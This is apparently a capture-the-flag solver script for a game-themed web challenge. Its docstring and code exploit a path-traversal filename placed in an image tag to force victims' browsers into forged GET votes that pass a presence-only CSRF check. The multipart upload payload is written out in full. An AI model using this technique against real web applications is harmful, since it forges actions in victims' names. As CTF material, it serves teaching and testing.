#!/usr/bin/env python3
"""
AmongSus — solver.

Intended bug: your profile picture is published at /assets/players/<name>, where
<name> is a filename you fully control, and that name is dropped verbatim into an
  <img src="/assets/players/<name>">
on the voting screen. The vote endpoint (a) also accepts GET, and (b) "validates"
its CSRF token by only checking that *some* value is present. So a filename like

    ../../api/game/<id>/vote?target=<crew>&csrf=anything

turns the crew's own browser, while it is rendering your badge, into a GET vote
against a fellow crewmate.

Flow:
  1. register an account (you are the Impostor)
  2. start a match and read the roster (game id + the crewmate ids)
  3. set your profile-picture *filename* to the path-traversal vote payload
  4. eliminate one crewmate bot -> triggers the emergency meeting
  5. the surviving crewmate bots open the voting screen; their browsers fetch
     your badge <img> -> a same-origin GET vote is cast against a crewmate
  6. add your own vote for that crewmate; it reaches 2 votes, is ejected, the
     Impostor reaches parity and wins -> flag.

Usage: python3 solve.py [BASE_URL]      (default http://127.0.0.1:3000)
"""
import json, sys, time, urllib.request, urllib.error, urllib.parse, uuid

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000").rstrip("/")

# shared cookie jar across requests
import http.cookiejar
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))


def req(path, data=None, headers=None, raw=None, method=None):
    url = BASE + path
    body = None
    h = {"User-Agent": "amongsus-solver"}
    if headers:
        h.update(headers)
    if raw is not None:
        body = raw
    elif data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with opener.open(r, timeout=20) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def jreq(path, data=None, headers=None, method=None):
    s, b = req(path, data, headers=headers, method=method)
    try:
        return s, json.loads(b)
    except Exception:
        return s, b


def main():
    user = "impostor_" + uuid.uuid4().hex[:6]
    print(f"[*] target {BASE}")
    print(f"[*] registering {user}")
    s, j = jreq("/api/register", {"username": user, "password": "pw"})
    assert s == 200, (s, j)

    # start a match (begins on the free-roam map, phase = "play")
    s, j = jreq("/api/game/new", method="POST")
    assert s == 200, (s, j)
    gid = j["game"]
    print(f"[*] match {gid} started (play phase)")

    # read the roster: pick one crewmate to eliminate, and another to frame.
    s, st = jreq(f"/api/game/{gid}/state")
    crew = [p for p in st["players"] if p["role"] == "crew"]
    victim = crew[0]["id"]            # the one we kill to start the meeting
    frame = crew[1]["id"]             # the one we make the crew vote out
    print(f"[*] will eliminate {victim} ({crew[0]['name']}), frame {frame} ({crew[1]['name']})")

    # Upload a profile picture whose multipart filename= is the payload. The
    # picture is published under that filename, which gets dropped into
    # <img src="/assets/players/NAME"> on the voting page, so it path-traverses
    # back to the vote endpoint and casts a GET vote (the CSRF token just has to
    # be *present*). The image bytes are irrelevant — the browser normalises the
    # path away and never actually fetches the picture.
    payload = f"../../../../api/game/{gid}/vote?target={frame}&csrf={uuid.uuid4().hex}"
    boundary = "----amongsus" + uuid.uuid4().hex
    part = (
        f'--{boundary}\r\n'
        f'Content-Disposition: form-data; name="pfp"; filename="{payload}"\r\n'
        f"Content-Type: image/png\r\n\r\n"
    ).encode() + b"\x89PNG\r\n\x1a\n" + f"\r\n--{boundary}--\r\n".encode()
    s, b = req("/api/pfp", raw=part,
               headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
    print(f"[*] profile-picture uploaded (filename= is the payload) -> {s} {b[:160]}")
    assert s == 200, b

    # eliminate one crewmate bot -> triggers the emergency meeting
    print(f"[*] eliminating crewmate {victim}")
    jreq(f"/api/game/{gid}/kill", {"target": victim})

    # wait for the meeting (a survivor reports the body, or the 25s fuse fires)
    for _ in range(100):
        s, st = jreq(f"/api/game/{gid}/state")
        if st.get("phase") in ("meeting", "ended"):
            break
        time.sleep(0.5)

    # pile our own vote onto the framed crewmate (POST, with a CSRF token present)
    print(f"[*] casting our vote for {frame}")
    jreq(f"/api/game/{gid}/vote", {"target": frame}, headers={"X-CSRF-Token": "anything"})

    # wait for the meeting to resolve (bots render our badge -> GET-vote the frame)
    for _ in range(60):
        s, st = jreq(f"/api/game/{gid}/state")
        if st.get("result"):
            print(f"[*] result: {st['result']}")
            if st.get("flag"):
                print("\n[+] FLAG:", st["flag"])
                return 0
            print("[-] game resolved without impostor win:",
                  json.dumps(st, indent=2))
            return 1
        time.sleep(0.5)
    print("[-] timed out waiting for result")
    return 1


if __name__ == "__main__":
    sys.exit(main())
